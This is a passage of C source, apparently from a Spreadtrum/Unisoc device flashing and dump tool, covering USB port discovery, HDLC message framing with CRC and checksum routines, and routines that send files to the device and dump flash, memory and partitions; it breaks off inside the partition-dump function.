#include "common.h"
#include "spd_calibration.h"
#include <libxml/parser.h>
char fn_partlist[80] = { 0 };
char savepath[ARGV_LEN] = { 0 };
DA_INFO_T Da_Info = { 0 };
partition_t gPartInfo = { 0 };
extern int g_spl_size;
extern int g_rpmb_pagecnt;
extern int g_w_force;
extern int w_force_repart;
extern uint8_t *g_fdl1_img;
extern size_t g_fdl1_img_size;
static int isCancel;
void signal_handler(int sig) {
	isCancel = 1;
}

void signal_exit(int sig) {
	exit(1);
}

int my_mkdir(const char *path) {
#if _WIN32
	if (CreateDirectoryA(path, NULL)) return 0;
#else
	if (mkdir(path, 0777) == 0) return 0;
#endif
	return 1;
}

void my_rmdir(const char *path, int remove_all) {
	char *fn;
#if _WIN32
	char searchPath[ARGV_LEN];
	snprintf(searchPath, ARGV_LEN, "%s\\*", path);
	WIN32_FIND_DATAA findData;
	HANDLE hFind = FindFirstFileA(searchPath, &findData);
	if (hFind == INVALID_HANDLE_VALUE) {
		DBG_LOG("Error opening directory.\n");
		return;
	}
	if (remove_all)
		do {
			if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
			fn = findData.cFileName;
			char fullPath[1024];
			snprintf(fullPath, sizeof(fullPath), "%s/%s", path, fn);
			remove(fullPath);
		} while (FindNextFileA(hFind, &findData));
	FindClose(hFind);
	RemoveDirectoryA(path);
#else
	DIR *dir;
	struct dirent *entry;
	if ((dir = opendir(path)) == NULL || (entry = readdir(dir)) == NULL) {
		DBG_LOG("Error opening directory.\n");
		return;
	}
	if (remove_all)
		do {
			struct stat st;
			fn = entry->d_name;
			if (stat(fn, &st) == 0 && S_ISDIR(st.st_mode))
				continue;
			char fullPath[1024];
			snprintf(fullPath, sizeof(fullPath), "%s/%s", path, fn);
			remove(fullPath);
		} while ((entry = readdir(dir)));
	closedir(dir);
	rmdir(path);
#endif
}

//we registered this in atexit, don't call it manually
void clean_tmpdir(void) {
	if (savepath[0]) my_rmdir(savepath, 0);
}

#if _WIN32
BOOL WINAPI ConsoleHandler(DWORD dwCtrlType) {
	if (dwCtrlType == CTRL_CLOSE_EVENT) {
		clean_tmpdir();
		return TRUE;
	}
	return FALSE;
}
#endif

#if !USE_LIBUSB
DWORD curPort = 0;
DWORD *FindPort(const char *USB_DL) {
	const GUID GUID_DEVCLASS_PORTS = { 0x4d36e978, 0xe325, 0x11ce,{ 0xbf, 0xc1, 0x08, 0x00, 0x2b, 0xe1, 0x03, 0x18 } };
	HDEVINFO DeviceInfoSet;
	SP_DEVINFO_DATA DeviceInfoData;
	DWORD dwIndex = 0;
	DWORD count = 0;
	DWORD *ports = NULL;

	DeviceInfoSet = SetupDiGetClassDevs(&GUID_DEVCLASS_PORTS, NULL, NULL, DIGCF_PRESENT);

	if (DeviceInfoSet == INVALID_HANDLE_VALUE) {
		DBG_LOG("Failed to get device information set. Error code: %ld\n", GetLastError());
		return 0;
	}

	DeviceInfoData.cbSize = sizeof(SP_DEVINFO_DATA);

	while (SetupDiEnumDeviceInfo(DeviceInfoSet, dwIndex, &DeviceInfoData)) {
		char friendlyName[MAX_PATH];
		DWORD dataType = 0;
		DWORD dataSize = sizeof(friendlyName);

		SetupDiGetDeviceRegistryPropertyA(DeviceInfoSet, &DeviceInfoData, SPDRP_FRIENDLYNAME, &dataType, (BYTE *)friendlyName, dataSize, &dataSize);
		char *result = strstr(friendlyName, USB_DL);
		if (result != NULL) {
			char portNum_str[4];
			strncpy(portNum_str, result + strlen(USB_DL) + 5, 3);
			portNum_str[3] = 0;

			DWORD portNum = strtoul(portNum_str, NULL, 0);
			DWORD *temp = (DWORD *)realloc(ports, (count + 2) * sizeof(DWORD));
			if (temp == NULL) {
				DBG_LOG("Memory allocation failed.\n");
				SetupDiDestroyDeviceInfoList(DeviceInfoSet);
				free(ports);
				ports = NULL;
				return NULL;
			}
			ports = temp;
			ports[count] = portNum;
			count++;
		}
		++dwIndex;
	}

	SetupDiDestroyDeviceInfoList(DeviceInfoSet);
	if (count > 0) ports[count] = 0;
	return ports;
}
#else
libusb_device *curPort = NULL;
libusb_device **FindPort(int pid) {
	libusb_device **devs;
	int usb_cnt, count = 0;
	libusb_device **ports = NULL;

	usb_cnt = libusb_get_device_list(NULL, &devs);
	if (usb_cnt < 0) {
		DBG_LOG("Get device list error\n");
		return NULL;
	}
	for (int i = 0; i < usb_cnt; i++) {
		libusb_device *dev = devs[i];
		struct libusb_device_descriptor desc;
		int r = libusb_get_device_descriptor(dev, &desc);
		if (r < 0) {
			DBG_LOG("Failed to get device descriptor\n");
			continue;
		}
		if (desc.idVendor == 0x1782 && (pid == 0 || desc.idProduct == pid)) {
			libusb_device **temp = (libusb_device **)realloc(ports, (count + 2) * sizeof(libusb_device *));
			if (temp == NULL) {
				DBG_LOG("Memory allocation failed.\n");
				libusb_free_device_list(devs, 1);
				free(ports);
				ports = NULL;
				return NULL;
			}
			ports = temp;
			ports[count++] = dev;
			libusb_ref_device(dev);
		}
	}
	libusb_free_device_list(devs, 1);
	if (count > 0) ports[count] = NULL;
	return ports;
}
#endif

#ifdef _MSC_VER
void usleep(unsigned int us) {
	Sleep(us / 1000);
}
#endif

extern int bListenLibusb;
extern int bToolMode;
extern int m_bOpened;

void print_mem(FILE *f, uint8_t *buf, size_t len) {
	size_t i; int a, j, n;
	for (i = 0; i < len; i += 16) {
		n = len - i;
		if (n > 16) n = 16;
		for (j = 0; j < n; j++) fprintf(f, "%02x ", buf[i + j]);
		for (; j < 16; j++) fprintf(f, " ");
		fprintf(f, " |");
		for (j = 0; j < n; j++) {
			a = buf[i + j];
			fprintf(f, "%c", a > 0x20 && a < 0x7f ? a : '.');
		}
		fprintf(f, "|\n");
	}
}

void print_string(FILE *f, const void *src, size_t n) {
	size_t i; int a, b = 0;
	const uint8_t *buf = (const uint8_t *)src;
	fprintf(f, "\"");
	for (i = 0; i < n; i++) {
		a = buf[i]; b = 0;
		switch (a) {
		case '"': case '\\': b = a; break;
		case 0: b = '0'; break;
		case '\b': b = 'b'; break;
		case '\t': b = 't'; break;
		case '\n': b = 'n'; break;
		case '\f': b = 'f'; break;
		case '\r': b = 'r'; break;
		}
		if (b) fprintf(f, "\\%c", b);
		else if (a >= 32 && a < 127) fprintf(f, "%c", a);
		else fprintf(f, "\\x%02x", a);
	}
	fprintf(f, "\"\n");
}

#if USE_LIBUSB
void find_endpoints(libusb_device_handle *dev_handle, int result[4]) {
	int endp_in = -1, endp_out = -1, endp_in_blk = 0, endp_out_blk = 0;
	int i, k, err;
	//struct libusb_device_descriptor desc;
	struct libusb_config_descriptor *config;
	libusb_device *device = libusb_get_device(dev_handle);
	if (!device)
		ERR_EXIT("libusb_get_device failed\n");
	//if (libusb_get_device_descriptor(device, &desc) < 0)
	// ERR_EXIT("libusb_get_device_descriptor failed");
	err = libusb_get_config_descriptor(device, 0, &config);
	if (err < 0)
		ERR_EXIT("libusb_get_config_descriptor failed : %s\n", libusb_error_name(err));

	for (k = 0; k < config->bNumInterfaces; k++) {
		const struct libusb_interface *interface;
		const struct libusb_interface_descriptor *interface_desc;
		int claim = 0;
		interface = config->interface + k;
		if (interface->num_altsetting < 1) continue;
		interface_desc = interface->altsetting + 0;
		for (i = 0; i < interface_desc->bNumEndpoints; i++) {
			const struct libusb_endpoint_descriptor *endpoint;
			endpoint = interface_desc->endpoint + i;
			if (endpoint->bmAttributes == 2) {
				int addr = endpoint->bEndpointAddress;
				err = 0;
				if (addr & 0x80) {
					if (endp_in >= 0) ERR_EXIT("more than one endp_in\n");
					endp_in = addr;
					endp_in_blk = endpoint->wMaxPacketSize;
					claim = 1;
				}
				else {
					if (endp_out >= 0) ERR_EXIT("more than one endp_out\n");
					endp_out = addr;
					endp_out_blk = endpoint->wMaxPacketSize;
					claim = 1;
				}
			}
		}
		if (claim) {
			i = interface_desc->bInterfaceNumber;
#if LIBUSB_DETACH
			err = libusb_kernel_driver_active(dev_handle, i);
			if (err > 0) {
				DBG_LOG("kernel driver is active, trying to detach\n");
				err = libusb_detach_kernel_driver(dev_handle, i);
				if (err < 0)
					ERR_EXIT("libusb_detach_kernel_driver failed : %s\n", libusb_error_name(err));
			}
#endif
			err = libusb_claim_interface(dev_handle, i);
			if (err < 0)
				ERR_EXIT("libusb_claim_interface failed : %s\n", libusb_error_name(err));
			break;
		}
	}
	if (endp_in < 0) ERR_EXIT("endp_in not found\n");
	if (endp_out < 0) ERR_EXIT("endp_out not found\n");
	libusb_free_config_descriptor(config);

	//DBG_LOG("USB endp_in=%02x, endp_out=%02x\n", endp_in, endp_out);

	result[0] = endp_in;
	result[1] = endp_out;
	result[2] = endp_in_blk;
	result[3] = endp_out_blk;
}
#endif

#define RECV_BUF_LEN (0x8000)
spdio_t *spdio_init(int flags) {
	uint8_t *p; spdio_t *io;

	p = (uint8_t *)malloc(sizeof(spdio_t) + RECV_BUF_LEN + (4 + 0x10000 + 2) * 4 + 4);
	io = (spdio_t *)p;
	if (!p) ERR_EXIT("malloc failed\n");
	memset(io, 0, sizeof(spdio_t));
	p += sizeof(spdio_t);
	io->flags = flags;
	io->recv_buf = p; p += RECV_BUF_LEN;
	io->raw_buf = p; p += 4 + 0x10000 + 2;
	io->temp_buf = p + 5;
	io->untranscode_buf = p; p += 4 + 0x10000 + 4;
	io->enc_buf = p;
	io->timeout = 3000;
	memset(io->recv_buf, 0, 8);
	return io;
}

void spdio_free(spdio_t *io) {
	if (!io) return;
	if (!bToolMode) {
#if _WIN32
		if (!bListenLibusb) {
			PostThreadMessage(io->iThread, WM_QUIT, 0, 0);
			WaitForSingleObject(io->hThread, INFINITE);
			CloseHandle(io->hThread);
		}
#endif
#if USE_LIBUSB
		if (bListenLibusb) stopUsbEventHandle();
		libusb_close(io->dev_handle);
		libusb_exit(NULL);
#else
		call_DisconnectChannel(io->handle);
		if (io->m_dwRecvThreadID) DestroyRecvThread(io);
		call_Uninitialize(io->handle);
		destroyClass(io->handle);
#endif
	}
	free(io->ptable);
	free(io);
}

int spd_transcode(uint8_t *dst, uint8_t *src, int len) {
	int i, a, n = 0;
	for (i = 0; i < len; i++) {
		a = src[i];
		if (a == HDLC_HEADER || a == HDLC_ESCAPE) {
			if (dst) dst[n] = HDLC_ESCAPE;
			n++;
			a ^= 0x20;
		}
		if (dst) dst[n] = a;
		n++;
	}
	return n;
}

int spd_transcode_max(uint8_t *src, int len, int n) {
	int i, a;
	for (i = 0; i < len; i++) {
		a = src[i];
		a = a == HDLC_HEADER || a == HDLC_ESCAPE ? 2 : 1;
		if (n < a) break;
		n -= a;
	}
	return i;
}

unsigned spd_crc16(unsigned crc, const void *src, unsigned len) {
	uint8_t *s = (uint8_t *)src; int i;
	crc &= 0xffff;
	while (len--) {
		crc ^= *s++ << 8;
		for (i = 0; i < 8; i++)
			crc = crc << 1 ^ ((0 - (crc >> 15)) & 0x11021);
	}
	return crc;
}

#define CHK_FIXZERO 1
#define CHK_ORIG 2

unsigned spd_checksum(unsigned crc, const void *src, int len, int final) {
	uint8_t *s = (uint8_t *)src;

	while (len > 1) {
		crc += s[1] << 8 | s[0]; s += 2;
		len -= 2;
	}
	if (len) crc += *s;
	if (final) {
		crc = (crc >> 16) + (crc & 0xffff);
		crc += crc >> 16;
		crc = ~crc & 0xffff;
		if (len < final)
			crc = crc >> 8 | (crc & 0xff) << 8;
	}
	return crc;
}

void encode_msg(spdio_t *io, int type, const void *data, size_t len) {
	uint8_t *p, *p0; unsigned chk;

	if (len > 0xffff)
		ERR_EXIT("message too long\n");

	io->send_buf = io->enc_buf;
	if (type == BSL_CMD_CHECK_BAUD) {
		memset(io->enc_buf, HDLC_HEADER, len);
		io->enc_len = len;
		*(io->untranscode_buf + 1) = HDLC_HEADER;
		return;
	}

	p = p0 = io->untranscode_buf + 1;
	WRITE16_BE(p, type); p += 2;
	WRITE16_BE(p, len); p += 2;
	memcpy(p, data, len); p += len;

	len = p - p0;
	if (io->flags & FLAGS_CRC16)
		chk = spd_crc16(0, p0, len);
	else {
		// if (len & 1) *p++ = 0;
		chk = spd_checksum(0, p0, len, CHK_FIXZERO);
	}
	WRITE16_BE(p, chk); p += 2;

	io->raw_len = len = p - p0;

	if (io->flags & FLAGS_TRANSCODE) {
		p = io->enc_buf;
		*p++ = HDLC_HEADER;
		len = spd_transcode(p, p0, len);
	}
	else {
		p = io->untranscode_buf;
		*p++ = HDLC_HEADER;
		io->send_buf = io->untranscode_buf;
	}
	p[len] = HDLC_HEADER;
	io->enc_len = len + 2;
}

void encode_msg_nocpy(spdio_t *io, int type, size_t len) {
	uint8_t *p, *p0; unsigned chk;

	if (len > 0xffff)
		ERR_EXIT("message too long\n");

	io->send_buf = io->enc_buf;
	if (type == BSL_CMD_CHECK_BAUD) {
		memset(io->enc_buf, HDLC_HEADER, len);
		io->enc_len = len;
		*(io->untranscode_buf + 1) = HDLC_HEADER;
		return;
	}

	p = p0 = io->untranscode_buf + 1;
	WRITE16_BE(p, type); p += 2;
	WRITE16_BE(p, len); p += 2;
	p += len;

	len = p - p0;
	if (io->flags & FLAGS_CRC16)
		chk = spd_crc16(0, p0, len);
	else {
		// if (len & 1) *p++ = 0;
		chk = spd_checksum(0, p0, len, CHK_FIXZERO);
	}
	WRITE16_BE(p, chk); p += 2;

	io->raw_len = len = p - p0;

	if (io->flags & FLAGS_TRANSCODE) {
		p = io->enc_buf;
		*p++ = HDLC_HEADER;
		len = spd_transcode(p, p0, len);
	}
	else {
		p = io->untranscode_buf;
		*p++ = HDLC_HEADER;
		io->send_buf = io->untranscode_buf;
	}
	p[len] = HDLC_HEADER;
	io->enc_len = len + 2;
}

void encode_rawpack_nocpy(spdio_t *io) {
	uint8_t *p, *p0; unsigned chk;

	size_t len = READ16_BE(io->untranscode_buf + 3);

	io->send_buf = io->enc_buf;

	p = p0 = io->untranscode_buf + 1;
	p += 4;
	p += len;

	len = p - p0;
	if (io->flags & FLAGS_CRC16)
		chk = spd_crc16(0, p0, len);
	else {
		// if (len & 1) *p++ = 0;
		chk = spd_checksum(0, p0, len, CHK_FIXZERO);
	}
	WRITE16_BE(p, chk); p += 2;

	io->raw_len = len = p - p0;

	if (io->flags & FLAGS_TRANSCODE) {
		p = io->enc_buf;
		*p++ = HDLC_HEADER;
		len = spd_transcode(p, p0, len);
	}
	else {
		p = io->untranscode_buf;
		*p++ = HDLC_HEADER;
		io->send_buf = io->untranscode_buf;
	}
	p[len] = HDLC_HEADER;
	io->enc_len = len + 2;
}

void restart_program() {
#if defined(_MYDEBUG) && defined(_WIN32)
	char exePath[MAX_PATH];
	if (!GetModuleFileNameA(NULL, exePath, MAX_PATH)) exit(0);
	FreeConsole();
	AllocConsole();
	STARTUPINFO si = { 0 };
	si.cb = sizeof(si);
	PROCESS_INFORMATION pi;
	if (CreateProcessA(exePath, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
		CloseHandle(pi.hProcess);
		CloseHandle(pi.hThread);
	}
#endif
	exit(0);
}

int send_msg(spdio_t *io) {
	int ret;
	if (!io->enc_len)
		ERR_EXIT("empty message\n");

	if (m_bOpened == -1) {
		spdio_free(io);
		DBG_LOG("[send] device removed, exiting...\n");
		restart_program();
	}
	if (io->verbose >= 2) {
		DBG_LOG("send (%d):\n", io->enc_len);
		print_mem(stderr, io->send_buf, io->enc_len);
	}
	else if (io->verbose >= 1) {
		if (*(io->untranscode_buf + 1) == HDLC_HEADER)
			DBG_LOG("send: check baud\n");
		else if (io->raw_len >= 4) {
			DBG_LOG("send: type = 0x%02x, size = %d\n",
				READ16_BE(io->untranscode_buf + 1), READ16_BE(io->untranscode_buf + 3));
		}
		else DBG_LOG("send: unknown message\n");
	}

#if USE_LIBUSB
	int err = libusb_bulk_transfer(io->dev_handle, io->endp_out, io->send_buf, io->enc_len, &ret, io->timeout);
	if (err < 0) ERR_EXIT("usb_send failed : %s\n", libusb_error_name(err));
	if (!((unsigned)io->enc_len % io->endp_out_blk)) {
		int dummy;
		libusb_bulk_transfer(io->dev_handle, io->endp_out, NULL, 0, &dummy, io->timeout);
	}
#else
	ret = call_Write(io->handle, io->send_buf, io->enc_len);
#endif
	if (ret != io->enc_len)
		ERR_EXIT("usb_send failed (%d / %d)\n", ret, io->enc_len);

	return ret;
}

int recv_read_data(spdio_t *io) {
	int len;

	if (m_bOpened == -1) {
		spdio_free(io);
		ERR_EXIT("[recv] device removed, exiting...\n");
	}
#if USE_LIBUSB
	int err = libusb_bulk_transfer(io->dev_handle, io->endp_in, io->recv_buf, RECV_BUF_LEN, &len, io->timeout);
	if (err == LIBUSB_ERROR_NO_DEVICE)
		ERR_EXIT("connection closed\n");
	else if (err < 0) {
		DBG_LOG("usb_recv failed : %s\n", libusb_error_name(err)); return 0;
	}
#else
	len = call_Read(io->handle, io->recv_buf, RECV_BUF_LEN, io->timeout);
#endif
	if (len < 0) {
		DBG_LOG("usb_recv failed, ret = %d\n", len); return 0;
	}

	if (io->verbose >= 2) {
		DBG_LOG("recv (%d):\n", len);
		print_mem(stderr, io->recv_buf, len);
	}
	io->recv_len = len;
	return len;
}

int recv_transcode(spdio_t *io, const uint8_t *buf, int buf_len, int *plen, int *is_decoded) {
	int a, pos = 0, nread = io->raw_len, head_found = 0;
	static int esc = 0;
	if (*plen == 6) nread = 0;
	if (nread) head_found = 1;

	while (pos < buf_len) {
		a = buf[pos++];
		if (io->flags & FLAGS_TRANSCODE) {
			if (esc && a != (HDLC_HEADER ^ 0x20) &&
				a != (HDLC_ESCAPE ^ 0x20)) {
				DBG_LOG("unexpected escaped byte (0x%02x)\n", a); return 0;
			}
			if (a == HDLC_HEADER) {
				if (!head_found) head_found = 1;
				else if (!nread) continue;
				else if (nread < *plen) {
					DBG_LOG("received message too short\n"); return 0;
				}
				else break;
			}
			else if (a == HDLC_ESCAPE) {
				esc = 0x20;
			}
			else {
				if (!head_found) continue;
				if (nread >= *plen) {
					DBG_LOG("received message too long\n"); return 0;
				}
				io->raw_buf[nread++] = a ^ esc;
				esc = 0;
			}
		}
		else {
			if (!head_found && a == HDLC_HEADER) {
				if (buf[pos] == buf[pos + 1]) {
					memcpy(io->raw_buf, buf + 1, buf_len - 2);
					*is_decoded = 1;
					nread = buf_len - 2;
					break;
				}
				head_found = 1;
				continue;
			}
			if (nread == *plen) {
				if (a != HDLC_HEADER) {
					DBG_LOG("expected end of message\n"); return 0;
				}
				break;
			}
			io->raw_buf[nread++] = a;
		}
		if (nread == 4) {
			a = READ16_BE(io->raw_buf + 2); // len
			*plen = a + 6;
		}
	}
	io->raw_len = nread;
	return nread;
}

extern int fdl1_loaded;
int recv_check_crc(spdio_t *io) {
	int a, nread = io->raw_len, plen = READ16_BE(io->raw_buf + 2) + 6;

	if (nread < 6) {
		DBG_LOG("received message too short\n"); return 0;
	}

	if (nread != plen) {
		DBG_LOG("bad length (%d, expected %d)\n", nread, plen); return 0;
	}

	a = READ16_BE(io->raw_buf + plen - 2);
	if (fdl1_loaded == 0 && !(io->flags & FLAGS_CRC16)) {
		int chk1, chk2;
		chk1 = spd_crc16(0, io->raw_buf, plen - 2);
		if (a == chk1) io->flags |= FLAGS_CRC16;
		else {
			chk2 = spd_checksum(0, io->raw_buf, plen - 2, CHK_ORIG);
			if (a == chk2) fdl1_loaded = 1;
			else {
				DBG_LOG("bad checksum (0x%04x, expected 0x%04x or 0x%04x)\n", a, chk1, chk2);
				return 0;
			}
		}
	}
	else {
		int chk = (io->flags & FLAGS_CRC16) ?
			spd_crc16(0, io->raw_buf, plen - 2) :
			spd_checksum(0, io->raw_buf, plen - 2, CHK_ORIG);
		if (a != chk) {
			DBG_LOG("bad checksum (0x%04x, expected 0x%04x)\n", a, chk);
			return 0;
		}
	}

	if (io->verbose == 1)
		DBG_LOG("recv: type = 0x%02x, size = %d\n",
			READ16_BE(io->raw_buf), READ16_BE(io->raw_buf + 2));

	return nread;
}

int recv_msg_orig(spdio_t *io) {
	int plen = 6;
	memset(io->recv_buf, 0, 8);
	while (1) {
		if (!recv_read_data(io)) return 0;
		int is_decoded = 0;
		if (!recv_transcode(io, io->recv_buf, io->recv_len, &plen, &is_decoded)) return 0;
		if (is_decoded || (plen == io->raw_len && recv_check_crc(io))) return io->raw_len;
	}
}

#if !USE_LIBUSB
int recv_msg_async(spdio_t *io) {
	DWORD bWaitCode = WaitForSingleObject(io->m_hOprEvent, io->timeout);
	if (bWaitCode != WAIT_OBJECT_0) {
		return 0;
	}
	else {
		ResetEvent(io->m_hOprEvent);
		return io->raw_len;
	}
}
#else
int recv_msg_async(spdio_t *io) {
	return 0;
}
#endif

extern int fdl2_executed;
int recv_msg(spdio_t *io) {
	int ret;
	for (;;) {
		if (io->m_dwRecvThreadID) ret = recv_msg_async(io);
		else ret = recv_msg_orig(io);
		// only retry in fdl2 stage
		if (!ret) {
			if (fdl2_executed) {
#if !USE_LIBUSB
				if (io->raw_len) { call_Clear(io->handle); io->raw_len = 0; }
#endif
				send_msg(io);
				if (io->m_dwRecvThreadID) ret = recv_msg_async(io);
				else ret = recv_msg_orig(io);
				if (!ret) break;
			}
			else break;
		}
		if (recv_type(io) != BSL_REP_LOG) break;
		DBG_LOG("BSL_REP_LOG: ");
		print_string(stderr, io->raw_buf + 4, READ16_BE(io->raw_buf + 2));
	}
	return ret;
}

int recv_msg_timeout(spdio_t *io, int timeout) {
	int old = io->timeout, ret;
	io->timeout = old > timeout ? old : timeout;
	ret = recv_msg(io);
	io->timeout = old;
	return ret;
}

unsigned recv_type(spdio_t *io) {
	//if (io->raw_len < 6) return -1;
	return READ16_BE(io->raw_buf);
}

int send_and_check(spdio_t *io) {
	int ret;
	send_msg(io);
	ret = recv_msg(io);
	if (!ret) ERR_EXIT("timeout reached\n");
	if ((ret = recv_type(io)) != BSL_REP_ACK) {
		DBG_LOG("unexpected response (0x%04x)\n", ret);
		return -1;
	}
	return 0;
}

int check_confirm(const char *name) {
	char c;
	DBG_LOG("Answer \"y\" to confirm the \"%s\" command: ", name);
	fflush(stdout);
	if (scanf(" %c", &c) != 1) return 0;
	while (getchar() != '\n');
	if (tolower(c) == 'y') return 1;
	return 0;
}

uint8_t *loadfile(const char *fn, size_t *num, size_t extra) {
	size_t n, j = 0; uint8_t *buf = 0;
	FILE *fi = fopen(fn, "rb");
	if (fi) {
		fseek(fi, 0, SEEK_END);
		n = ftell(fi);
		size_t total = n + extra;
		if (n && total >= n) {
			fseek(fi, 0, SEEK_SET);
			buf = (uint8_t *)malloc(n + extra);
			if (buf) j = fread(buf, 1, n, fi);
		}
		fclose(fi);
	}
	if (num) *num = j;
	return buf;
}

void send_buf(spdio_t *io,
	uint32_t start_addr, int end_data,
	unsigned step, uint8_t *mem, unsigned size) {
	uint32_t i, n;
	uint32_t *data = (uint32_t *)io->temp_buf;
	WRITE32_BE(data, start_addr);
	WRITE32_BE(data + 1, size);

	encode_msg_nocpy(io, BSL_CMD_START_DATA, 4 * 2);
	if (send_and_check(io)) exit(1);
	for (i = 0; i < size; i += n) {
		n = size - i;
		// n = spd_transcode_max(mem + i, size - i, 2048 - 2 - 6);
		if (n > step) n = step;
		encode_msg(io, BSL_CMD_MIDST_DATA, mem + i, n);
		send_msg(io);
		int ret = recv_msg(io);
		if (ret) {
			if ((ret = recv_type(io)) != BSL_REP_ACK) DBG_LOG("unexpected response (0x%04x)\n", ret);
		}
		else if (i + n == size) return;
		else ERR_EXIT("timeout reached\n");
	}
	if (end_data) {
		encode_msg_nocpy(io, BSL_CMD_END_DATA, 0);
		send_and_check(io);
	}
}

size_t send_file(spdio_t *io, const char *fn,
	uint32_t start_addr, int end_data, unsigned step,
	unsigned src_offs, unsigned src_size) {
	uint8_t *mem; size_t size = 0;
	mem = loadfile(fn, &size, 0);
	if (!mem) ERR_EXIT("loadfile(\"%s\") failed\n", fn);
	if ((uint64_t)size >> 32) ERR_EXIT("file too big\n");
	if (size < src_offs) ERR_EXIT("required offset larger than file size\n");
	size -= src_offs;
	if (src_size) {
		if (size < src_size) DBG_LOG("required size larger than file size\n");
		else size = src_size;
	}
	send_buf(io, start_addr, end_data, step, mem + src_offs, size);
	free(mem);
	DBG_LOG("SEND %s to 0x%x\n", fn, start_addr);
	return size;
}

static const char *get_basename(const char *fn) {
	const char *p1 = strrchr(fn, '/');
	const char *p2 = strrchr(fn, '\\');
	const char *p = (p1 > p2) ? p1 : p2;
	return p ? p + 1 : fn;
}

char *get_fix_fn(const char *fn) {
	char *fix_fn = calloc(1024, 1);
	if (!fix_fn) ERR_EXIT("malloc failed\n");
	const char *base = get_basename(fn);
	if (savepath[0])
		sprintf(fix_fn, "%s/%s", savepath, base);
	else
		sprintf(fix_fn, "%s", base);
	return fix_fn;
}

FILE *my_fopen(const char *fn, const char *mode) {
	char *fix_fn = get_fix_fn(fn);
	FILE *ret = fopen(fix_fn, mode);
	free(fix_fn);
	return ret;
}

unsigned dump_flash(spdio_t *io,
	uint32_t addr, uint32_t start, uint32_t len,
	const char *fn, unsigned step) {
	uint32_t n, offset, nread;
	int ret;
	FILE *fo = my_fopen(fn, "wb");
	if (!fo) ERR_EXIT("fopen(dump) failed\n");

	for (offset = start; offset < start + len; ) {
		uint32_t *data = (uint32_t *)io->temp_buf;
		n = start + len - offset;
		if (n > step) n = step;

		WRITE32_BE(data, addr);
		WRITE32_BE(data + 1, n);
		WRITE32_BE(data + 2, offset);

		encode_msg_nocpy(io, BSL_CMD_READ_FLASH, 4 * 3);
		send_msg(io);
		ret = recv_msg(io);
		if (!ret) ERR_EXIT("timeout reached\n");
		if ((ret = recv_type(io)) != BSL_REP_READ_FLASH) {
			DBG_LOG("unexpected response (0x%04x)\n", ret);
			break;
		}
		nread = READ16_BE(io->raw_buf + 2);
		if (n < nread)
			ERR_EXIT("unexpected length\n");
		if (fwrite(io->raw_buf + 4, 1, nread, fo) != nread)
			ERR_EXIT("fwrite(dump) failed\n");
		offset += nread;
		if (n != nread) break;
	}
	DBG_LOG("Read Flash Done: 0x%08x+0x%x, target: 0x%x, read: 0x%x\n", addr, start, len, offset - start);
	fclose(fo);
	return offset;
}

unsigned dump_mem(spdio_t *io,
	uint32_t start, uint32_t len, const char *fn, unsigned step) {
	uint32_t n, offset, nread;
	int ret;
	FILE *fo = my_fopen(fn, "wb");
	if (!fo) ERR_EXIT("fopen(dump) failed\n");

	for (offset = start; offset < start + len; ) {
		uint32_t *data = (uint32_t *)io->temp_buf;
		n = start + len - offset;
		if (n > step) n = step;

		WRITE32_BE(data, offset);
		WRITE32_BE(data + 1, n);
		WRITE32_BE(data + 2, 0); // unused

		encode_msg_nocpy(io, BSL_CMD_READ_FLASH, 12);
		send_msg(io);
		ret = recv_msg(io);
		if (!ret) ERR_EXIT("timeout reached\n");
		if ((ret = recv_type(io)) != BSL_REP_READ_FLASH) {
			DBG_LOG("unexpected response (0x%04x)\n", ret);
			break;
		}
		nread = READ16_BE(io->raw_buf + 2);
		if (n < nread)
			ERR_EXIT("unexpected length\n");
		if (fwrite(io->raw_buf + 4, 1, nread, fo) != nread)
			ERR_EXIT("fwrite(dump) failed\n");
		offset += nread;
		if (n != nread) break;
	}
	DBG_LOG("Read Mem Done: 0x%08x, target: 0x%x, read: 0x%x\n", start, len, offset - start);
	fclose(fo);
	return offset;
}

int copy_to_wstr(uint16_t *d, size_t n, const char *s) {
	size_t i; int a = -1;
	for (i = 0; a && i < n; i++) { a = s[i]; WRITE16_LE(d + i, a); }
	return a;
}

int copy_from_wstr(char *d, size_t n, const uint16_t *s) {
	size_t i; int a = -1;
	for (i = 0; a && i < n; i++) { d[i] = a = s[i]; if (a >> 8) break; }
	return a;
}

void select_partition(spdio_t *io, const char *name,
	uint64_t size, int mode64, int cmd) {
	uint32_t t32; uint64_t n64;
	struct pkt {
		uint16_t name[36];
		uint32_t size, size_hi; uint64_t dummy;
	} *pkt_ptr;
	int ret;
	pkt_ptr = (struct pkt *)io->temp_buf;
	ret = copy_to_wstr(pkt_ptr->name, 36, name);
	if (ret) ERR_EXIT("name too long\n");
	n64 = size;
	WRITE32_LE(&pkt_ptr->size, n64);
	if (mode64) {
		t32 = n64 >> 32;
		WRITE32_LE(&pkt_ptr->size_hi, t32);
	}

	encode_msg_nocpy(io, cmd, 72 + (mode64 ? 16 : 4));
}

#if !_WIN32
unsigned long long GetTickCount64() {
	struct timespec now;
	clock_gettime(CLOCK_MONOTONIC, &now);
	return now.tv_sec * 1000 + now.tv_nsec / 1000000;
}
#endif

#define PROGRESS_BAR_WIDTH 40

void print_progress_bar(uint64_t done, uint64_t total, unsigned long long time0) {
	static int completed0 = 0;
	static uint64_t done0 = 0;
	unsigned long long time = GetTickCount64();
	if (completed0 == PROGRESS_BAR_WIDTH) { completed0 = 0; done0 = 0; }
	int completed = (int)(PROGRESS_BAR_WIDTH * done / (double)total);
	if (completed != completed0) {
		int remaining = PROGRESS_BAR_WIDTH - completed;
		DBG_LOG("[");
		for (int i = 0; i < completed; i++) {
			DBG_LOG("=");
		}
		for (int i = 0; i < remaining; i++) {
			DBG_LOG(" ");
		}
		DBG_LOG("]%6.1f%% Speed:%6.2fMb/s\r", 100 * done / (double)total, (double)1000 * done / (time - time0) / 1024 / 1024);
		completed0 = completed;
		done0 = done;
	}
}

extern uint64_t fblk_size;
// fn can be lite
uint64_t dump_partition(spdio_t *io,
	const char *name, uint64_t start, uint64_t len,
	const char *fn, unsigned step) {
	uint32_t n, nread, t32; uint64_t offset, n64, saved_size = 0;
	int ret, mode64 = (start + len) >> 32, is_bsp = 0;
	char name_tmp[36];

	if (!strcmp(name, "super")) dump_partition(io, "metadata", 0, check_partition(io, "metadata", 1), "metadata", step);
	else if (!strncmp(name, "userdata", 8)) { if (!check_confirm("read userdata")) return 0; }
	else if (strstr(name, "nv1")) {
		strcpy(name_tmp, name);
